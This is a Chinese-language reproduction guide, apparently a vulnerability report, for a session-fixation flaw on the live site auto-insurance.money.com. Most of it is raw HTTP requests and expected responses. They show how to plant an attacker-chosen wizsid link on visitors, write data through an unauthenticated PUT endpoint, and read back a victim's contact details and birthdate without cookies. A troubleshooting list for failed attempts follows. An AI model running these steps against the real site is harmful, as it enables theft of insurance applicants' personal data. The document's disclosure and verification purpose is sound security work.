# auto-insurance.money.com wizsid 会话固定 / 跨客户端会话交接

## 一句话
漏斗会话标识 `wizsid` 可由 URL 的 `?wizsid=` 任意指定，服务端无条件接受并回写成 `SID`，同时为其**确定性**签发 `encwizsid`（同一 wizsid 在任何客户端得到的 encwizsid 字节一致）。写接口 `/kube/sessionhandler/`（PUT）与读接口 `/kube/sessioncachehandler/`（GET）均不校验 Cookie / 来源 / CSRF，仅凭 wizsid（或派生 encwizsid）定位对象，且「最后写入者覆盖」。于是验证者自选 GUID 投放 `?wizsid=<GUID>` 链接给任意新访客，访客正常填表的数据（PII + 归因）全部落入该对象，验证者无 Cookie 即可读回或反向污染。

## 受影响面
- 入口：`https://auto-insurance.money.com/?wizsid=<attacker-chosen-guid>&c=<channel>`
- 写：`PUT https://auto-insurance.money.com/kube/sessionhandler/`
- 读：`GET https://auto-insurance.money.com/kube/sessioncachehandler/?encwizsid=<derived>&product=auto`
- 决策：`GET https://auto-insurance.money.com/kube/decisionhandler/?product=auto&slideTree=default&wizsid=<guid>&mobile=0`
- 会话 cookie：`SID=<wizsid>`、`encwizsid=<确定性派生值>`

## 前置条件
1. 无需账号 / Cookie / CSRF token。
2. 验证者自选一个 GUID 作为 wizsid（建议全零模式 UUID，避免撞真实会话）。
3. 把 `?wizsid=<该值>` 链接投放给目标访客（页面/广告/邮件）；访客漏斗正常提交即完成写入。
4. 验证者用同一 wizsid 请求首页，即可拿到服务端确定性签发的 encwizsid（不需要受害者 Cookie）。
5. 全程只写自建假数据，串行 ≥3s/发。

## 第 1 步：基线（默认由服务端生成）
```
GET / HTTP/1.1
Host: auto-insurance.money.com
(无 Cookie)
```
期望：
```
HTTP 200
Set-Cookie: SID=<UUID>
Set-Cookie: encwizsid=<URL-encoded>
HTML: window.history.pushState(publisherData,'', '...?wizsid=<UUID>')
```

## 第 2 步：URL 传入 wizsid 被无条件采纳
```
GET /?wizsid=2078f1aa-bbcc-4dd0-8ee1-000000000001&c=control-channel0019 HTTP/1.1
Host: auto-insurance.money.com
(全新 jar X，无 Cookie)
```
期望：
```
HTTP 200 / ~8992B
Set-Cookie: SID=2078f1aa-bbcc-4dd0-8ee1-000000000001
Set-Cookie: encwizsid=aJyCvMsjqpTv4ueMrdWlIY6mqrfQ1Ax%252B%252B5dJqFzKfOEvAeO6KO8e8Bmz2sj2TH1q
```

用**另一个互不相关的全新 jar Y** 请求同一 URL：`encwizsid` 字节完全一致 ⇒ 该映射只由 wizsid 决定，与客户端上下文无关，是「只按 wizsid 的指针」。

## 第 3 步：无 Cookie 写入（受害者侧等价动作）
```
PUT /kube/sessionhandler/ HTTP/1.1
Host: auto-insurance.money.com
Content-Type: application/json
(无 Cookie)

{"wizsid":"2078f1aa-bbcc-4dd0-8ee1-000000000001",
 "id":"2078f1aa-bbcc-4dd0-8ee1-000000000001",
 "upsertSession":true,
 "session":{"wizsid":"2078f1aa-bbcc-4dd0-8ee1-000000000001","product":"auto",
   "contact":{"first_name":"XMARK","email":"x@example.com","primary_phone":"5550001111",
     "address":"1 Test St","city":"Testville","state":"NY","zip_code":"10001",
     "birthdate":"1990-01-01"}},
 "tracking":{}}
```
期望：`HTTP 200`，body `Completed session success for wizsid: 2078f1aa-... (2530 bytes)`

另一客户端上下文再以同一 wizsid 写第二份资料（YMARK / ym@example.com / 5550002222 / 9 Victim Rd / CA / 90210 / 1991-02-02）→ 同样 200（2540 bytes）。两个客户端在写同一对象。

## 第 4 步：用 X 的 encwizsid 读回 Y 写入的数据
```
GET /kube/sessioncachehandler/?encwizsid=aJyCvMsjqpTv4ueMrdWlIY6mqrfQ1Ax%252B%252B5dJqFzKfOEvAeO6KO8e8Bmz2sj2TH1q&product=auto HTTP/1.1
Host: auto-insurance.money.com
(无 Cookie)
```
期望：
```
HTTP 200 / ~2654B
{"completedSession":{"session":{"wizsid":"2078f1aa-...","contact":{
  "first_name":"YMARK","last_name":"Visitor","email":"ym@example.com",
  "primary_phone":"5550002222","address":"9 Victim Rd","city":"Othertown",
  "state":"CA","zip_code":"90210","birthdate":"1991-02-02"}}}}
```
即第二客户端写入的数据被第一客户端的 encwizsid 读回，且覆盖更早记录（最后写入者覆盖）。

注意：`encwizsid` 原值里含 `%252F`、`%252B`（是二次编码的字面量），请求时必须**逐字节原样**带回，重新 URL-encode 会导致解密失败。

## 第 5 步：决策接口同机理（补充证据）
```
GET /kube/decisionhandler/?product=auto&slideTree=default&wizsid=2078f1aa-bbcc-4dd0-8ee1-000000000001&mobile=0 HTTP/1.1
Host: auto-insurance.money.com
(无 Cookie)
```
期望：`HTTP 200 / ~19559B`，`response.userId` 等于由该 wizsid 派生的 enc 串。

## 阴性对照（必做，排除「接口对所有人返回同一默认对象」）
```
GET /kube/sessioncachehandler/ HTTP/1.1
→ 400 / 55  {"msg":"Encrypted Wizsid and product must be provided"}

GET /kube/sessioncachehandler/?encwizsid=test&product=auto HTTP/1.1
→ 400      {"msg":"Error decrypting wizsid"}
```

## 判据汇总（三条同时成立即会话固定/交接）
1. 传入的 wizsid 被原样回写成 `SID`，且服务端为其签发 `encwizsid`。
2. 同一 wizsid 在两个互不相关的客户端上得到**字节一致**的 `encwizsid`（客户端无关）。
3. 一个客户端写入的数据可被另一个客户端上下文用同一 wizsid 的 encwizsid 无 Cookie 读回，且为最后写入者覆盖。
4. 阴性对照返回 400，排除公共默认对象误报。

## 失败时的常见原因
- `encwizsid` 被二次编码/解码：必须原样带回 `%252F`、`%252B` 字面量，否则 `Error decrypting wizsid`。
- `product` 不匹配：读写都需 `product=auto`，错值会 400 或落到别的对象。
- `encwizsid` 与 wizsid 不配套：必须对同一 wizsid 现取，不能跨 wizsid 复用。
- 目标已修：服务端开始轮换/重签 SID、校验 wizsid 来源或拒绝客户端提交的 wizsid → 链断；先看 `Set-Cookie: SID` 是否仍等于传入值。
- 浏览器已持旧 SID：服务端可能优先用 cookie，需全新 jar / 清 cookie 复测。
- CDN/WAF 挑战返回 HTML 挑战页：不要误判接口不可用，换直连或降速重试。
- 仅在自建 wizsid 与自建假数据上验证，禁止读取/污染真实 lead。
